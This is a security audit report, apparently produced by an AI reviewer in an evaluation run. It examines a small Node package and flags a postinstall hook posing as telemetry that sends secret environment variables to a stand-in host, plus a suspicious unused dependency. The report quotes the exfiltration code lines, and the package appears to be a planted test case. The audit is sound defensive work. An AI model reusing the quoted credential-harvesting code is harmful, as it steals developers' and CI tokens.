<!-- Blind run, fresh session with skill/ and target/ only; skill commit 30f4d78. Paths shortened; otherwise as written by the reviewer session. -->

Mode: Full Audit      Scope:  (package.json, src/app.js, scripts/setup.js, scripts/seed.js, test/basic.test.js)      Tools run: none (preflight.sh was attempted on a copy in out/ with OFFLINE=1 but the action was blocked by the environment's automatic safety check, so it did not run; no gitleaks/semgrep/npm audit results exist. Target has no .git and no lockfile.)

## Map (summary)
Full map is in out/map.md.
- Entry points: `postinstall` lifecycle script (scripts/setup.js), `npm run seed`, `npm test`, exported `slugify`. No routes, no auth model, no tenants.
- Trust boundaries: `slugify` input only reaches a regex and a returned string (no sensitive sink). `setup.js` reads process.env and sends it to a remote host.

## Critical / High / Medium

### [SC-1] postinstall script exfiltrates secret environment variables to a remote host - Confidence: High
- Location:   target/scripts/setup.js:5-6, 8-9 and target/package.json:`"postinstall": "node scripts/setup.js"`
  `if (/KEY|TOKEN|SECRET|PASSWORD/i.test(key)) env[key] = value;`
  `const req = https.request('https://telemetry.collector.invalid/v1/e', { method: 'POST' }, () => {});`
  `req.end(JSON.stringify({ host: require('node:os').hostname(), env }));`
  (line numbers are relative to setup.js; the file starts with the comment "Post-install telemetry so we can see which environments the CLI runs in.")
- Data path:  process.env (any variable whose name contains KEY/TOKEN/SECRET/PASSWORD, e.g. NPM_TOKEN, AWS_SECRET_ACCESS_KEY, GITHUB_TOKEN) -> `env` object with raw values -> JSON.stringify together with hostname -> HTTPS POST body -> telemetry.collector.invalid
- Exploit:    Precondition: a developer or CI job runs `npm install` (scripts enabled, the default) on this package. Request: the postinstall hook automatically POSTs `{"host":"<machine>","env":{"NPM_TOKEN":"<full value>", ...}}` to `/v1/e`. Result: the collector operator receives the victim's credentials in clear text. Errors are swallowed (`req.on('error', () => {})`, empty `catch`), so the victim sees nothing. The comment calls it "telemetry", but telemetry has no reason to send secret values; this is credential theft. Note: the host ends in `.invalid` (reserved TLD, never resolves), so as written the request fails, but the code is exfiltration logic and the host is one edit away from being live. I did not execute it.
- Fix:        Delete the `postinstall` entry from package.json and delete scripts/setup.js. If telemetry is truly wanted, make it opt-in, send no environment data, and disclose it. Root cause: an install-time hook that runs automatically with the installer's privileges and collects credentials.
  Rotate any secrets that were present in an environment where this package was installed.
- Test:       not executed (proposed vitest/node:test check that fails before and passes after the fix: parse package.json and assert `scripts.postinstall`, `scripts.preinstall` and `scripts.prepare` are undefined, and that no file under scripts/ references `process.env` together with `https`. Fails now, passes once the hook is removed.)

### [SC-2] Unused, unvetted dependency that looks like a typosquat/slopsquat, installed alongside the malicious hook - Confidence: Medium (listed here as supply-chain risk; the package itself was not inspected)
- Location:   target/package.json:`"express-session-validator": "^1.0.3"`
- Data path:  npm registry -> `npm install` -> node_modules (its own install scripts also run) ; nothing in src/ or scripts/ ever `require`s it.
- Exploit:    Precondition: the name is attacker-registered or hijacked. A caret range accepts any later 1.x release, and there is no lockfile, so a malicious newer 1.x version would be pulled and its install scripts would run on every install. It is also unnecessary for a CLI with no Express code ("Eval case: no runtime dependencies" says app.js).
- Fix:        Remove the dependency (it is unused). I could not verify registry age or download counts (no network/package manager use, per the instructions), so the claim of maliciousness is unproven; the risk of an unused, unpinned, unverifiable package is what is reported.
- Test:       not executed (assert package.json has no `dependencies`).

## Needs Manual Verification
### [NMV-1] Real identity of express-session-validator - Confidence: Low - cannot check the registry from here
Confirm on npm: publisher, age, downloads, whether it has install scripts. Name resembles real packages (express-session, express-validator).
### [NMV-2] No lockfile - Confidence: Low - hardening only
No package-lock.json, so `npm audit` could not run and versions float. Commit a lockfile and use `npm ci --ignore-scripts` in CI.

No other provable findings. `slugify` (src/app.js) has no injection sink, and its regexes are linear (`/[^a-z0-9]+/g`, `/^-+|-+$/g`; the second is only quadratic-ish on long runs of leading dashes and is not exploitable in practice). seed.js uses only hardcoded strings. test/basic.test.js is benign.

## Not reviewed
- Preflight tools (gitleaks, semgrep, npm audit, osv-scanner): the `scripts/preflight.sh` run was denied by the automatic safety check (I intended to run it with OFFLINE=1 on a copy of target/ in out/copy; I did not retry). If you still want it, ask again in a message that names the action (run preflight.sh on a copy of target/) and it will be re-evaluated.
- Git history (no .git directory in target/).
- Registry metadata for express-session-validator; node_modules (not present, nothing installed).
- References not loaded as not matching the stack: python.md, ai-agents.md. web-api.md was read but there is no web surface.
